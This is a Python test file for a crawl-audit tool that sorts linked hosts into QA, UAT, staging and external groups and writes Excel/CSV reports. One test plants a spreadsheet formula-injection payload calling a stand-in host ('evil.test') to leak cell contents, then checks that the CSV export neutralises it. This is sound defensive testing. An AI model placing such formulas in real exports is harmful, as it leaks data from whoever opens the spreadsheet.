"""Non-Domain / environment URL audit: host classification by policy, and the separate report built only from what
the crawl recorded (existing data untouched)."""
import os
import sqlite3

import openpyxl

from qc6 import host_audit as ha


def test_classification_policy():
    p = ha.Policy("www.example-shop.test")
    assert p.domain == "example-shop.test"
    cases = {"www.example-shop.test": "Primary", "example-shop.test": "Primary", "bmqa.example-shop.test": "QA",
             "bmuat.example-shop.test": "UAT", "qa-www.example-shop.test": "QA", "uat2.example-shop.test": "UAT",
             "dev.example-shop.test": "Dev / staging", "staging.example-shop.test": "Dev / staging",
             "preprod.example-shop.test": "Dev / staging", "api.example-shop.test": "Other subdomain",
             "10.2.3.4": "Dev / staging", "localhost": "Dev / staging", "example.com": "External",
             "aqua.example-shop.test": "Other subdomain"}
    for host, want in cases.items():
        assert p.classify(host) == want, (host, p.classify(host))
    q = ha.Policy("www.example-shop.test", {"allowed_subdomains": ["api", "cdn*"], "external_allowed": ["youtube.com"],
                                          "qa_patterns": ["*test*"]})
    assert q.classify("api.example-shop.test") == "Allowed subdomain" and q.classify("cdn2.example-shop.test") == "Allowed subdomain"
    assert q.classify("www.youtube.com") == "External (allowed)" and q.classify("bmtest.example-shop.test") == "QA"
    assert q.classify("bmqa.example-shop.test") == "Other subdomain"                 # patterns replaced by the site's own
    assert ha.Policy("shop.example.co.in").domain == "example.co.in"


def _db(path):
    c = sqlite3.connect(path)
    c.executescript("""
      CREATE TABLE on_page_source_pages (job_id, source_page_url, page_type);
      CREATE TABLE on_page_link_relationships (id INTEGER PRIMARY KEY, job_id, source_page_url, found_url, normalized_found_url,
        found_url_type, found_url_scope, representative_location, occurrence_count);
      CREATE TABLE on_page_validation_cache (job_id, normalized_url, http_status, status_bucket, final_url, first_seen_source_url);
      CREATE TABLE on_page_image_relationships (id INTEGER PRIMARY KEY, job_id, source_page_url, image_url, normalized_image_url,
        image_type, representative_location, occurrence_count);
      CREATE TABLE on_page_image_validation_cache (job_id, normalized_url, http_status, status_bucket, final_url, first_seen_source_url);
    """)
    j = "RUN7"
    rel = []
    for i in range(1, 6):
        page = f"https://www.example-shop.test/clp/{i}"
        c.execute("INSERT INTO on_page_source_pages VALUES (?, ?, 'CLP')", (j, page))
        rel += [(j, page, "https://bmqa.example-shop.test/x", "https://bmqa.example-shop.test/x", "ANCHOR", "INTERNAL", "Breadcrumb", 1),
                (j, page, "https://www.example-shop.test/ok", "https://www.example-shop.test/ok", "ANCHOR", "INTERNAL", "Main content", 2)]
    page = "https://www.example-shop.test/pdp/1"
    c.execute("INSERT INTO on_page_source_pages VALUES (?, ?, 'PDP')", (j, page))
    rel += [(j, page, "http://bmuat.example-shop.test/p/1", "http://bmuat.example-shop.test/p/1", "CANONICAL", "INTERNAL", "Head", 1),
            (j, page, "https://example.com/a", "https://example.com/a", "ANCHOR", "EXTERNAL", "Footer", 1)]
    c.executemany("INSERT INTO on_page_link_relationships (job_id, source_page_url, found_url, normalized_found_url, found_url_type, "
                  "found_url_scope, representative_location, occurrence_count) VALUES (?,?,?,?,?,?,?,?)", rel)
    c.executemany("INSERT INTO on_page_validation_cache VALUES (?,?,?,?,?,?)", [
        (j, "https://bmqa.example-shop.test/x", 200, "2xx", "https://bmqa.example-shop.test/x", "https://www.example-shop.test/clp/1"),
        (j, "http://bmuat.example-shop.test/p/1", 301, "3xx", "https://www.example-shop.test/p/1", page),
        (j, "https://example.com/a", 200, "2xx", "https://example.com/a", page)])
    c.execute("INSERT INTO on_page_image_relationships (job_id, source_page_url, image_url, normalized_image_url, image_type, "
              "representative_location, occurrence_count) VALUES (?,?,?,?,?,?,?)",
              (j, page, "https://staging.example-shop.test/i.jpg", "https://staging.example-shop.test/i.jpg", "HTTPS_IMAGE", "Main content", 1))
    c.commit()
    c.close()


def test_report_aggregates_by_host_template_component(tmp_path, monkeypatch):
    from qc6.settings import settings
    monkeypatch.setattr(settings, "data_dir", str(tmp_path))
    os.makedirs(tmp_path / "runs" / "7")
    db = str(tmp_path / "runs" / "7" / "coverage.db")
    _db(db)
    before = open(db, "rb").read()
    site = {"primary_host": "www.example-shop.test", "settings": {}}
    out = str(tmp_path / "nd.xlsx")
    res = ha.write_report(7, site, {}, out, csv_path=str(tmp_path / "nd.csv"))
    assert open(db, "rb").read() == before                         # the crawl data isn't touched
    assert res["counts"] == {"QA": 5, "UAT": 1, "External": 1, "Dev / staging": 1} and res["issues"] == 3
    wb = openpyxl.load_workbook(out, read_only=True)
    assert wb.sheetnames[:3] == ["Summary", "Issues", "Hosts"] and "QA-UAT-Dev-subdomain URLs" in wb.sheetnames
    issues = [r for r in wb["Issues"].iter_rows(values_only=True)]
    qa = next(r for r in issues[1:] if r[0] == "QA")
    assert qa[1:6] == ("QA URL found", "bmqa.example-shop.test", "CLP", "Breadcrumb", 5)          # one row = one ticket
    uat = next(r for r in issues[1:] if r[0] == "UAT")
    assert uat[3:5] == ("PDP", "Canonical") and uat[8] == 1                                     # http://, canonical
    rows = [r for r in wb["QA-UAT-Dev-subdomain URLs"].iter_rows(values_only=True)]
    assert len(rows) == 1 + 7 and not any("www.example-shop.test/ok" in str(r[5]) for r in rows)    # external: own sheet
    ext = [r for r in wb["External URLs"].iter_rows(values_only=True)]
    assert len(ext) == 2 and ext[1][0] == "https://example.com/a" and ext[1][3] == "Footer" and ext[1][9] == 1
    assert len(open(tmp_path / "nd.csv", encoding="utf-8-sig").read().splitlines()) == 1 + 8        # every row in the CSV
    u = next(r for r in rows if r[8] == "UAT")
    assert u[11] == 301 and "redirects to www.example-shop.test" in u[17] and "http://" in u[17]
    st = next(r for r in rows if r[3] == "image")
    assert st[8] == "Dev / staging" and st[11] is None and "not validated" in st[17]
    f = ha.findings(db, "RUN7", ha.policy_for(site))
    assert {(r, h) for _, r, h, _, _ in f} == {("ENV_URL_QA", "bmqa.example-shop.test"), ("ENV_URL_UAT", "bmuat.example-shop.test"),
                                              ("ENV_URL_DEV", "staging.example-shop.test")}


def test_non_domain_csv_neutralises_formula_text_from_crawled_pages(tmp_path, monkeypatch):
    """SEC-1B (SEC-03): the raw link address and the page type come from the crawled site, so a page author can make
    them a spreadsheet formula. data/Non_Domain_URLs.csv keeps them as text: a leading apostrophe; nothing else changes."""
    import csv
    from qc6.settings import settings
    monkeypatch.setattr(settings, "data_dir", str(tmp_path))
    os.makedirs(tmp_path / "runs" / "7")
    db = str(tmp_path / "runs" / "7" / "coverage.db")
    _db(db)
    evil = '=HYPERLINK("http://evil.test/?d="&A1,"Open")'
    c = sqlite3.connect(db)
    c.execute("UPDATE on_page_link_relationships SET found_url = ? WHERE source_page_url = ? AND found_url_type = 'CANONICAL'",
              (evil, "https://www.example-shop.test/pdp/1"))
    c.execute("UPDATE on_page_source_pages SET page_type = '@SUM(1+1)' WHERE source_page_url = ?", ("https://www.example-shop.test/pdp/1",))
    c.commit()
    c.close()
    ha.write_report(7, {"primary_host": "www.example-shop.test", "settings": {}}, {}, str(tmp_path / "nd.xlsx"),
                    csv_path=str(tmp_path / "nd.csv"))
    rows = list(csv.reader(open(tmp_path / "nd.csv", encoding="utf-8-sig", newline="")))
    uat = next(r for r in rows[1:] if r[8] == "UAT")
    assert uat[4] == "'" + evil and uat[1] == "'@SUM(1+1)", uat
    assert uat[5] == "http://bmuat.example-shop.test/p/1" and uat[0] == "https://www.example-shop.test/pdp/1"   # URLs unchanged
    assert not any(cell[:1] in "=+-@\t\r\n" for r in rows for cell in r if cell), rows
